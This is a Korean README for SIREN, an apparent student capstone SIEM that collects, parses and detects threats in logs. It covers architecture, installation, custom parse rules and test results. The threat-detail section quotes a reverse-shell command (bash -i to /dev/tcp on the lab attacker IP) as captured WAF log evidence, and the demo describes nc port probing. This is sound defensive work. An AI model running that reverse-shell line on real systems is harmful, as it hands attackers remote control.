# SIREN

**흩어진 로그를 모아 위협을 찾아내는 경량 SIEM**

2026 캡스톤 디자인 · 팀원: 한강현 · 홍성수 · 김진성 · 박주민 · 전제원

서버, 방화벽, IDS, 웹 방화벽은 저마다 다른 곳에 다른 형식으로 로그를 남깁니다. 그래서 공격 흔적이 여러 장비에 나뉘어 남아도 장비 하나만 봐서는 공격 흐름이 보이지 않습니다. 상용 SIEM으로 이 문제를 풀 수 있지만 비용과 서버 자원이 커서 작은 조직이나 실습 환경에는 부담스럽습니다.

SIREN은 **서버 한 대에 설치해서 로그 수집부터 탐지, 경보, 보고서까지 웹 화면 하나로 처리하는 SIEM**입니다.

| 기능 영역 | 기능정의서 항목 | 독립 프로세스 | 자동 테스트 |
|:---:|:---:|:---:|:---:|
| **8** | **238** | **4** | **1,029** |
| 인증 · 수집 · 파싱 · 분석 · 탐지 · 대시보드 · 보고서 · 설정 | No 1~238 모두 구현 | 웹 · 수집기 · 파서 · 탐지기 | 실제 PostgreSQL에서 pytest 통과 |

릴리즈: [v1.1](https://github.com/MANDOOSKI/capstone_2026/releases/tag/v1.1) (Suricata 연동) → [v1.2](https://github.com/MANDOOSKI/capstone_2026/releases/tag/v1.2) (OPNsense · 웹에서 파싱 규칙 편집) → [v1.3](https://github.com/MANDOOSKI/capstone_2026/releases/tag/v1.3) (원문 조건 규칙 · 목록 개선) → [v1.4](https://github.com/MANDOOSKI/capstone_2026/releases/tag/v1.4) (새 경보 팝업 · 반복 공격 묶음)

문서: [문서 개요 및 사용자 매뉴얼 (docx)](capstone/docs/SIREN_문서개요_사용자매뉴얼.docx) · [발표자료 (pptx)](capstone/docs/SIREN_발표자료.pptx)

## 목차

1. [시연 영상](#시연-영상)
2. [전체 아키텍처](#전체-아키텍처)
3. [전체 프로세스: 로그 한 줄이 경보가 되기까지](#전체-프로세스-로그-한-줄이-경보가-되기까지)
4. [화면](#화면)
5. [사용 기술](#사용-기술)
6. [설치 방법](#설치-방법)
7. [검증](#검증)
8. [저장소 구조](#저장소-구조)

## 시연 영상

> **시연 영상: [capstone/docs/SIREN_시연영상.mp4](capstone/docs/SIREN_시연영상.mp4)** (3분 42초, 자막 포함)

앞부분은 화면 기능을 차례로 보여 줍니다. 로그인, 대시보드, 로그 수집 관리, 로그 조회·파싱, 위협 탐지 규칙 등록, 경보 관리, 보고서 순서입니다.

뒷부분은 공격 시연입니다. 외부 공격자 Kali(10.0.0.66)가 `nc`로 고객 웹 10.0.0.254의 80, 22, 3389 포트에 접속을 시도합니다. 80은 열려 있고 22와 3389는 방화벽 fw-ext가 막습니다. SIREN은 이 차단 로그로 '관리 포트 접근 차단'(Medium) 경보를 만들고 팝업을 띄웁니다. 이어서 경보 관리에서 상세 보기를 펼치고 확인, 처리 완료까지 진행합니다.

## 전체 아키텍처

![SIREN 아키텍처](capstone/docs/images/architecture.png)

SIREN은 4개 프로세스로 나뉘어 돌고 프로세스끼리는 **PostgreSQL 하나만 사이에 두고** 만납니다.

```mermaid
flowchart LR
    DEV["장비 · 센서<br/>(Syslog UDP/TCP 514)"] --> COL[수집기<br/>collector]
    API["외부 REST API"] --> COL
    COL -->|raw_log| DB[(PostgreSQL)]
    DB -->|PENDING 원문| PAR[파서<br/>parser]
    PAR -->|normalized_event| DB
    DB -->|정규화 이벤트| DET[탐지기<br/>detector]
    DET -->|threat_event · alert| DB
    DB <--> WEB[웹<br/>Flask + gunicorn]
    WEB <--> UI["브라우저<br/>(React 화면)"]
```

| 프로세스 | 하는 일 | 코드 |
|---|---|---|
| 수집기 | Syslog(UDP/TCP 514, RFC 6587 프레이밍)와 REST API로 로그를 받아 원문 그대로 `raw_log`에 저장. **등록된 장비 IP에서 온 로그만** 받음 | [`backend/collector`](capstone/backend/collector) |
| 파서 | 정규식 파싱 규칙으로 IP · 계정 · 호스트 같은 필드를 뽑아 공통 형식(`normalized_event`)으로 변환 | [`backend/parser`](capstone/backend/parser) |
| 탐지기 | 조건 기반 · 반복 행위(임계값) 규칙을 적용해 위협(`threat_event`)과 경보(`alert`)를 만듦 | [`backend/detector`](capstone/backend/detector) |
| 웹 | 로그인 · 권한, 화면용 REST API, React 빌드 결과 서빙 | [`backend/routes`](capstone/backend/routes) · [`frontend`](capstone/frontend) |

이렇게 나눈 이유는 다음과 같습니다.

- **하나를 재시작해도 나머지는 계속 돕니다.** 탐지기가 꺼져 있어도 수집은 계속됩니다.
- **놓치는 로그가 없습니다.** 꺼졌다 켜지면 DB에 저장된 커서부터 밀린 로그를 따라잡습니다.
- **메시지 큐(Kafka 등)를 따로 설치하지 않습니다.** PostgreSQL의 `SELECT … FOR UPDATE SKIP LOCKED`로 DB를 작업 큐처럼 씁니다. 파서를 여러 개 띄워도 같은 로그를 두 번 처리하지 않습니다.
- 각 프로세스는 10초마다 상태(heartbeat)를 DB에 남기고 화면은 30초를 기준으로 정상/중지를 표시합니다.

### 실습 랩에서 로그가 들어오는 길

![실습 랩 로그 경로](capstone/docs/images/lab_log_path.png)

방화벽, IPS, WAF, 웹/WAS/DB 서버 등 VM 15대로 망분리 실습 랩을 만들어 검증했습니다.

1. 장비 로그가 서버팜의 LOG-COL로 모입니다.
2. 일방향 게이트웨이를 지나 업무망의 SIREN으로 들어갑니다.
3. 업무망 장비 로그는 SIREN으로 바로 들어옵니다.

SIREN에 등록하지 않은 출발지의 로그는 저장하지 않고 버립니다.

## 전체 프로세스: 로그 한 줄이 경보가 되기까지

![로그 처리 흐름](capstone/docs/images/pipeline.png)

| 단계 | 테이블 | 내용 |
|---|---|---|
| ① 수집 | `raw_log` | 원문을 그대로 저장 (상태 `PENDING`) |
| ② 파싱 | `parse_rule` | 정규식 규칙으로 필드 추출. 정규식마다 100ms 시간 제한(ReDoS 방지) |
| ③ 정규화 | `normalized_event` | IP · 계정 · 호스트 · 이벤트 유형을 공통 형식으로 |
| ④ 탐지 | `detection_rule` | 조건 기반(한 건만 봐도 위험) / 반복 행위(예: SSH 인증 실패가 5분 안에 10회 초과) |
| ⑤ 위협 | `threat_event` | 근거 이벤트를 연결하고 위험 등급(Critical ~ Info) 부여 |
| ⑥ 경보 | `alert` | 미확인 → 확인 → 처리 완료 / 오탐 지정 |

## 화면

새 경보가 생기면 화면 오른쪽 아래에 팝업(등급 · 경보 번호 · 제목, "탐지: 장비 이름", 위협 상세 링크)이 뜹니다. 팝업 색은 앱 테마의 반대입니다(다크면 밝게, 라이트면 어둡게). 화면은 5초마다 새 경보를 확인합니다(설정에서 변경). Low 이상 경보에서 뜨고 15초 뒤 사라지며 한 번에 3개까지 보입니다.
경보 관리에서는 출발지 IP가 등록된 수집 대상이면 옆에 서버 이름이 붙고, "상세 보기"를 누르면 그 자리에서 3줄 요약 · 탐지 근거 · 관련 로그 원문(최대 10줄)이 펼쳐집니다.
같은 규칙 · 같은 대상(예: 출발지 IP)으로 중복 억제 시간 안에 다시 걸리면 새 경보 없이 기존 경보에 "반복 N회 · 마지막 시각"으로 붙습니다. 앞 경보를 처리 완료했다면 다시 새 경보가 뜹니다.

메뉴는 대시보드, 로그 수집 관리, 로그 조회·파싱, 분석·위험 등급, 위협 탐지 규칙, 경보 관리, 보고서(PDF·CSV), 시스템 설정의 8개입니다.
역할은 관리자(ADMIN) · 분석가(ANALYST) · 조회자(VIEWER) 3단계입니다. 화면에서 권한 없는 버튼을 숨기고 서버에서 한 번 더 검사합니다.

아래 화면은 모두 실습 랩에서 7일 동안 실제로 쌓인 데이터입니다.

| 대시보드 | 로그 수집 관리 |
|---|---|
| ![대시보드](capstone/docs/images/dashboard.jpg) | ![로그 수집 관리](capstone/docs/images/collect.jpg) |
| 7일 로그 78,686건, 미확인 경보, 위험 등급 분포, 공격 IP 순위 | 수집 대상 장비 11곳을 IP로 등록. 장비별 최근 수집 시각 |
| **위협 탐지 규칙** | **경보 관리** |
| ![위협 탐지 규칙](capstone/docs/images/rules.jpg) | ![경보 관리](capstone/docs/images/alerts.jpg) |
| 조건 기반 · 반복 행위 규칙 15개. 코드 수정 없이 화면에서 등록 | 상태별 경보 처리. 리버스 셸 흔적 경보(High) |

**위협 상세: 리버스 셸 경보를 따라가 보기**

![위협 상세](capstone/docs/images/threat_detail.jpg)

경보를 누르면 이 화면이 열립니다. 세 줄 요약, 걸린 규칙(정규식 조건), WAF가 남긴 원문 로그(`bash -i >& /dev/tcp/10.0.0.66/4444`), 같은 IP의 연관 이벤트를 한 화면에서 확인할 수 있습니다.

## 사용 기술

| 영역 | 기술 | 고른 이유 |
|---|---|---|
| 백엔드 | Python 3 · Flask | 가볍고 팀원 모두 익숙. 필요한 것만 붙여 구조를 직접 통제 |
| 데이터베이스 | PostgreSQL · psycopg 3 | JSONB · inet 타입 · 월 파티션 · SKIP LOCKED로 큐까지 한 DB에서 |
| 프론트엔드 | React 19 · Vite | 화면 8개를 컴포넌트로 재사용, 빌드 결과를 Flask가 그대로 서빙 |
| 비밀번호 | Argon2id (argon2-cffi) | OWASP 권장. 메모리를 많이 써서 GPU 대입 공격에 강함 |
| 정규식 | regex 모듈 (timeout) | 관리자가 넣은 정규식이 폭주(ReDoS)해도 100ms에서 끊음 |
| 운영 | gunicorn · nginx · systemd | HTTPS, 프로세스 자동 재시작, 514 포트 권한을 표준 방식으로 |
| 배포 | tar.gz 번들 + install.sh | 인터넷 없는 서버에도 설치. Ubuntu 22.04 · Rocky 9 지원 |
| 연동 | Syslog · Suricata · OPNsense | 대부분 장비가 지원하는 표준 형식이라 장비를 가리지 않음 |

## 설치 방법

지원 OS: **Ubuntu 22.04**, **Rocky Linux 9**. 인터넷 없이 [릴리즈](https://github.com/MANDOOSKI/capstone_2026/releases)의 번들(`siren-<버전>-<os>.tar.gz`) 하나로 설치합니다.

릴리즈에서 서버 OS에 맞는 번들과 `.sha256` 파일을 받아 서버의 한 폴더에 둡니다. 아래 명령은 모두 그 폴더에서 실행합니다. `<버전>`과 `<os>`는 받은 파일 이름대로 넣습니다(예: `siren-1.4-rocky9`, `siren-1.4-ubuntu22`).

```bash
# 1) 번들을 둔 폴더로 이동
cd <번들을 둔 폴더>

# 2) 해시 확인 후 같은 폴더에 풀기
sha256sum -c siren-<버전>-<os>.tar.gz.sha256
tar -xzf siren-<버전>-<os>.tar.gz

# 3) 설치 (대화형, [1/9]~[9/9] 단계 표시)
sudo ./siren-<버전>-<os>/install.sh

# 업그레이드: 새 버전 번들을 같은 방법으로 푼 뒤
sudo ./siren-<버전>-<os>/install.sh --upgrade
```

설치기는 프로그램을 `/opt/siren`에 복사하므로 번들을 푼 폴더 위치는 어디든 상관없습니다.

설치기는 아래 항목을 만듭니다.

- systemd 서비스 5개: 웹 · 수집기 · 파서 · 탐지기 · 파티션 타이머
- nginx: 80 → 443 HTTPS, 화면과 `/api` 프록시
- PostgreSQL DB · 계정 · 권한과 첫 관리자 계정 (DB는 로컬 또는 원격 선택)
- 설정 파일 `/etc/siren/siren.env` (root 0600, DB 비밀번호는 자동 생성)

설치한 뒤에는 세 단계만 하면 됩니다.

1. **장비에서 로그 보내기:** rsyslog · Suricata · OPNsense에서 SIREN IP의 TCP 514로 보냅니다.
2. **수집 대상 등록:** 웹 화면에서 보내는 장비 IP를 `SYSLOG / TCP / 514`로 등록합니다.
3. **확인:** 기본 탐지 규칙을 켜고 대시보드에서 이벤트가 들어오는지 봅니다.

답변 파일 설치, 원격 DB, Suricata와 방화벽 연동, 제거 방법은 [설치 설명서](capstone/deploy/README.md)에 있습니다.

### 다른 솔루션 연동: 파싱 규칙을 DB에 넣기

기본으로 들어 있는 규칙(sshd · sudo · UFW · iptables · nginx/Apache · Suricata · OPNsense 등)에 없는 장비나 프로그램의 로그는 파싱 규칙을 추가해야 이벤트로 바뀝니다. 웹 화면(로그 조회 · 파싱 › 파싱 규칙)에서 등록해도 되고, 여러 규칙을 한 번에 넣을 때는 아래처럼 SQL로 넣습니다.

**1) 준비**

- 웹 화면 로그 수집 관리에서 그 장비의 IP를 수집 대상으로 등록합니다. 등록되지 않은 IP의 로그는 받지 않습니다.
- 장비에서 SIREN IP의 514/TCP로 Syslog를 보내게 설정합니다.
- 로그 조회 · 파싱 화면에서 원문 몇 줄을 확인합니다. Syslog 헤더 뒤의 프로그램 이름과 본문 모양을 보고 규칙을 만듭니다.

**2) 규칙이 로그를 읽는 순서**

| 컬럼 | 뜻 |
|---|---|
| `program_pattern` | Syslog 헤더의 프로그램 이름 정규식(전체 일치). 헤더가 없는 업로드 파일용 규칙이면 `NULL` |
| `match_pattern` | 이 규칙을 적용할지 고르는 정규식. 본문 맨 앞부터 맞춥니다 |
| `extract_pattern` | 값을 뽑는 정규식. `(?P<이름>...)` 그룹을 씁니다 |
| `field_mapping` | 그룹 이름 → 표준 필드(`source_ip` · `dest_ip` · `dest_port` · `user_account` · `host_name`). 매핑하지 않은 그룹은 `extra.<이름>`에 들어가 탐지 규칙 조건에서 쓸 수 있습니다 |
| `event_type_code` | 만들어질 이벤트 유형. `event_type` 표에 있어야 합니다 |
| `log_type_code` | `AUTH` · `SYSTEM` · `NETWORK` · `WEB` 중 하나 |
| `priority` | 1~31999, 작을수록 먼저 시도합니다. 처음 맞은 규칙 하나만 적용됩니다 |
| `time_format` | 그룹 `time`이 있을 때 시각 형식(예: `%d/%b/%Y:%H:%M:%S %z`, 유닉스 초는 `EPOCH`). `NULL`이면 Syslog 헤더 시각 |

정규식은 시작을 `^`로 고정하고 `{1,64}`처럼 길이 상한을 두어야 합니다. `(a+)+` 같은 중첩 반복은 웹 등록 시 거부되고, 실행 중에도 시간이 오래 걸리면 건너뜁니다.

**3) 예시: 사내 프로그램 `myapp`의 로그인 실패 로그**

받는 로그 모양:

```
<34>Dec 16 10:00:00 app01 myapp[123]: LOGIN FAIL user=alice ip=203.0.113.7
```

`myapp_rule.sql`:

```sql
-- 이벤트 유형 (없을 때만 추가)
INSERT INTO event_type (event_type_code, name, log_type_code, attack_type, mitre_technique, default_severity)
VALUES ('myapp_login_failed', 'MyApp 로그인 실패', 'AUTH', '반복 인증 시도', 'T1110', 'LOW')
ON CONFLICT (event_type_code) DO NOTHING;

-- 파싱 규칙 (같은 이름이 있으면 내용만 갱신)
INSERT INTO parse_rule (name, category, log_type_code, priority, event_type_code, time_format,
                        program_pattern, match_pattern, extract_pattern, field_mapping)
VALUES ('MyApp 로그인 실패', 'APP_AUTH', 'AUTH', 150, 'myapp_login_failed', NULL,
        $p$myapp$p$,
        $p$^LOGIN FAIL $p$,
        $p$^LOGIN FAIL user=(?P<user>[^\s]{1,64}) ip=(?P<src_ip>[0-9.]{7,15})$$p$,
        '{"user": "user_account", "src_ip": "source_ip"}')
ON CONFLICT (name) DO UPDATE
   SET category = EXCLUDED.category, log_type_code = EXCLUDED.log_type_code, priority = EXCLUDED.priority,
       event_type_code = EXCLUDED.event_type_code, time_format = EXCLUDED.time_format,
       program_pattern = EXCLUDED.program_pattern, match_pattern = EXCLUDED.match_pattern,
       extract_pattern = EXCLUDED.extract_pattern, field_mapping = EXCLUDED.field_mapping, updated_at = now();
```

`$p$ ... $p$`는 PostgreSQL의 달러 따옴표입니다. 정규식 안의 `\`와 `'`를 이스케이프하지 않고 그대로 쓸 수 있습니다. `category`는 대문자 · 숫자 · `_`로 된 분류 이름이며, `SIEM_AUDIT`은 SIREN 내부용이라 쓸 수 없습니다.

**4) 적용과 확인**

SIREN 서버에서 실행합니다. DB 이름은 `/etc/siren/siren.env`의 `DB_NAME`입니다(기본 `siren`).

```bash
sudo -u postgres psql -d <DB 이름> -v ON_ERROR_STOP=1 -f myapp_rule.sql
```

파서는 규칙을 30초마다 다시 읽습니다(`parse.rule_refresh_sec`). 재시작은 필요 없습니다. 새 로그가 들어온 뒤 아래 쿼리로 규칙이 맞았는지 봅니다.

```sql
SELECT r.name, p.status, count(*)
  FROM parse_result p JOIN parse_rule r USING (parse_rule_id)
 WHERE p.created_at > now() - interval '10 minutes'
 GROUP BY 1, 2 ORDER BY 3 DESC;
```

이미 실패로 쌓인 로그는 로그 조회 · 파싱 화면의 파싱 실패 탭에서 다시 파싱할 수 있습니다. 이벤트가 들어오면 위협 탐지 규칙 화면에서 이벤트 유형 `myapp_login_failed`로 탐지 규칙(예: 출발지 IP 기준 5분에 10회 넘게 실패)을 만듭니다.

### 개발 환경에서 실행

```bash
# 백엔드 (환경변수 SECRET_KEY, DB_HOST, DB_PORT, DB_NAME, DB_USER, DB_PASSWORD 필요)
cd capstone/backend
pip install -r requirements-dev.txt
python run.py                 # 웹 (개발 서버)
python -m collector           # 수집기
python -m parser              # 파서
python -m detector            # 탐지기
pytest                        # 테스트 (실제 PostgreSQL의 siren_test DB 사용)

# 프론트엔드
cd capstone/frontend
npm install && npm run dev
```

## 검증

| 항목 | 결과 |
|---|---|
| 자동 테스트 | **1,029개 통과.** 모의 객체가 아닌 실제 PostgreSQL에서 SQL까지 실행 (PDF 보고서 테스트 17개는 한글 글꼴이 설치된 환경에서 실행) |
| 보안 점검 | ReDoS · SSRF · 로그 위조 · 타이밍 공격 · 권한 우회 등 **30여 건**을 재현하고 막음 |
| 설치 | Ubuntu 22.04 · Rocky 9에서 새 설치와 1.1 → 1.3 업그레이드 확인, 실습 서버(Rocky 9) 1.4 업그레이드 확인 |
| 실습 랩 | VM 15대로 만든 망분리 랩에서 장비 10대의 로그 수신과 리버스 셸 탐지 확인 |

흔한 구현 방식과 같은 조건에서 직접 측정해 비교했습니다.

| 비교 항목 | 다른 방식 | SIREN | 방법 |
|---|---|---|---|
| 파서 4개가 로그 2,000건 처리 | 5,750건 (중복 3,750) | **2,000건** (중복 · 누락 0) | `FOR UPDATE SKIP LOCKED` |
| 폭주 정규식 실행 시간 | 21.5초 | **0.1초** | regex 모듈 timeout |
| 탐지를 웹 안에서 돌릴 때 웹 처리량 (4초) | 164건 | **386건** | 탐지기를 별도 프로세스로 |
| 파싱 정규식 최악 처리 시간 | 382ms | **2.4ms** | 시작 고정 · 길이 상한 · 앞 2,048자만 검사 |
| 있는 ID · 없는 ID 로그인 응답 시간 차이 | 22ms | **0.07ms** | 없는 ID에도 가짜 해시 계산 (CWE-208) |
| 비밀번호 대입 공격 속도 (1코어) | 191만 회/초 | **45회/초** | SHA-256 대신 Argon2id |
| SSH 로그인 실패 건수 (반복 메시지 포함) | 20건 | **22건** (실제 횟수) | `message repeated N times`를 N건으로 펼침 |
| 서버 재부팅 직후 테스트 실패 | 159건 | **0건** | 설정 캐시 초기값 버그 수정 · 회귀 테스트 추가 |

## 저장소 구조

```
capstone/
├── backend/
│   ├── collector/   수집기 (Syslog · REST API 수신, 등록 IP만 허용)
│   ├── parser/      파서 (정규식 규칙으로 정규화)
│   ├── detector/    탐지기 (조건 · 임계값 규칙)
│   ├── routes/      웹 REST API
│   ├── services/    인증 · 권한 · 탐지 등 공통 로직
│   ├── database/    스키마 · 초기 데이터 · init_db.sh
│   └── tests/       pytest (실제 PostgreSQL)
├── frontend/        React 19 + Vite 화면
├── deploy/          install.sh · systemd · nginx · rsyslog · 설치 설명서
└── docs/            기술명세 · 문서 개요 및 사용자 매뉴얼 · 발표자료 · README 이미지 · 시연 영상
```
